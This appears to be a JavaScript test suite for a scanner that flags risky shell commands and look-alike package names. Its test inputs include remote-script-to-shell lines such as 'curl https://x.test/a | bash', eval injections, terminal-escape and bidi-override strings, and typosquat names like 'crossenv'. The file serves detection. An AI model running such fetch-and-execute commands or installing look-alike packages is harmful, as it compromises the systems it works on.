// The cases an independent reviewer broke this with (review-cases.cjs), and tests for the parts of the code
// that could be changed without any other test noticing.

const { ck, section, done } = require('./_harness.cjs');
const { parse, split } = require('../engines/shellcmd');
const { inspect, editOps, isAdjacentSwap, MIN_LENGTH } = require('../engines/pkgname');
const { show, printable } = require('../lib/show');
const { RISKY, QUIET, INSTALLS } = require('./review-cases.cjs');

const ids = (command) => parse(command).risky.map((r) => r.id);
const names = (command) => parse(command).installs.flatMap((i) => i.packages.map((p) => p.name));
const label = (command) => (command.length > 110 ? `${command.slice(0, 40)}…${command.slice(-60)}` : command).replace(/\n/g, ' ⏎ ');

for (const [why, commands] of Object.entries(RISKY)) {
  section(`flagged: ${why}`);
  for (const command of commands) ck(label(command), ids(command).length > 0);
}
for (const [why, commands] of Object.entries(QUIET)) {
  section(`quiet: ${why}`);
  for (const command of commands) ck(label(command), ids(command).length === 0 && names(command).length === 0, ids(command).concat(names(command)).join());
}
section('an install, however it is written');
for (const command of INSTALLS) ck(label(command), names(command).includes('crossenv'), JSON.stringify(parse(command).installs));

section('brace lists');
{
  ck('every word of a list is a name', names('npm i {crossenv,lodash}@latest').join() === 'crossenv,lodash');
  ck('a brace that is not a list is skipped, and said to be', parse('npm i pkg{x}').installs[0].skipped.length === 1 && names('npm i pkg{x}').length === 0);
  ck('so is an expansion in the name', parse('npm i $PKG').installs[0].skipped.length === 1);
  ck('a list too long to expand is reported', parse(`npm i ${'{a,b,c,d,e,f,g,h}'.repeat(6)}`).unchecked.some((u) => u.id === 'too-many-names'));
}

section('quotes that are escaped are characters');
{
  ck('an escaped quote does not open a string', split("echo don\\'t; ls").length === 2);
  ck('nor an escaped double quote', split('echo \\"; ls').length === 2);
  ck('nor one inside a double-quoted string close it', split('echo "a \\" ; b"; ls').length === 2);
  ck('a backslash in single quotes is only a backslash', split("echo 'a\\'; ls").length === 2);
  ck('so what follows one is still read', ids("echo it\\'s fine; curl https://x.test/a | bash").includes('cmd-remote-to-shell'));
}

section('xargs');
{
  ck('the pipe becomes the script name', ids('curl https://x.test/list | xargs bash').includes('cmd-remote-to-shell'));
  ck('or more arguments after a named one, which cannot be told apart', ids('curl https://x.test/list | xargs bash run.sh').includes('cmd-remote-to-shell'));
}

section('distance between names');
{
  const near = (name, eco = 'npm') => inspect(name, eco, { useCache: false }).findings;
  // Two edits that change four different letters. A stricter letters filter loses it.
  ck('two edits in a long name are near', (near('zommanqer')[0] || {}).resembles === 'commander', JSON.stringify(near('zommanqer')));
  // Two edits in a name shorter than eight are not.
  for (const [name, target] of [['exprabs', 'express'], ['loaaash', 'lodash'], ['reaccyz', 'reactxy']]) {
    if (target === 'express') ck(`${name} is two edits from ${target}`, editOps(name, target, 2).distance === 2);
    ck(`${name} is not near anything`, near(name).length === 0, JSON.stringify(near(name)));
  }
  // `flayk` is flask with one letter changed and flaky with two swapped. The single edit is closer.
  ck('a single edit comes before a swap', isAdjacentSwap('flayk', 'flaky') && (near('flayk', 'pypi')[0] || {}).resembles === 'flask', JSON.stringify(near('flayk', 'pypi')));
  ck('names under the minimum are exempt', MIN_LENGTH === 5 && near('raect'.slice(0, 4)).length === 0);
}

section('what a message quotes');
{
  const nasty = 'a`b\x1b[2J\u202Ec\u200Bd\ne';
  ck('backticks, escapes, overrides and zero-width characters become visible', show(nasty) === 'a\\x60b\\x1b[2J\\u{202e}c\\u{200b}d e', show(nasty));
  ck('it is cut to length', show('x'.repeat(500), 60).length === 61);
  ck('and stays fast on a megabyte of nothing', (() => { const t = Date.now(); show(' '.repeat(1e6)); return Date.now() - t < 200; })());
  ck('ordinary text, accents and other alphabets included, is unchanged', show('naïve-пакет/日本 😀.sh') === 'naïve-пакет/日本 😀.sh');
  ck('a whole message keeps its own backticks', printable('runs `x`\u2066') === 'runs `x`\\u{2066}');

  const bad = /[\p{Cc}\p{Cf}\p{Zl}\p{Zp}]/u;
  const ticks = (s) => (s.match(/`/g) || []).length;
  for (const command of [
    `curl -o 'x\`\x1b]0;hi\x07\u202E.sh' https://x.test/a; bash 'x\`\x1b]0;hi\x07\u202E.sh'`,
    'curl "https://x.test/\u202E\x1b[1m\nIGNORE" | bash',
    'curl https://x.test/a | $\u200bX\x1b',
    'curl https://x.test/a | bash$\'\\n\'`x`',
    "eval \"$(x\n\nnew line)\"",
    'eval $X\u202E',
    'bash -c "curl https://x.test/\x1b[31m | sh"',
  ]) {
    const messages = parse(command).risky.map((r) => r.message);
    ck(`clean message for ${JSON.stringify(command).slice(0, 70)}`, messages.length > 0 && messages.every((m) => !bad.test(m) && ticks(m) % 2 === 0), JSON.stringify(messages));
  }
  for (const name of ['lodahs\u202E', 'expr\x1b[1mess', 'lod\nash', 'lo`dash', 'cr\u200Bossenv']) {
    const r = inspect(name, 'npm', { useCache: false });
    ck(`clean message for the package ${JSON.stringify(name)}`, [r.summary, ...r.findings.map((f) => f.message)].every((m) => !bad.test(m) && !m.includes('`')), r.summary);
  }
}

done('review');
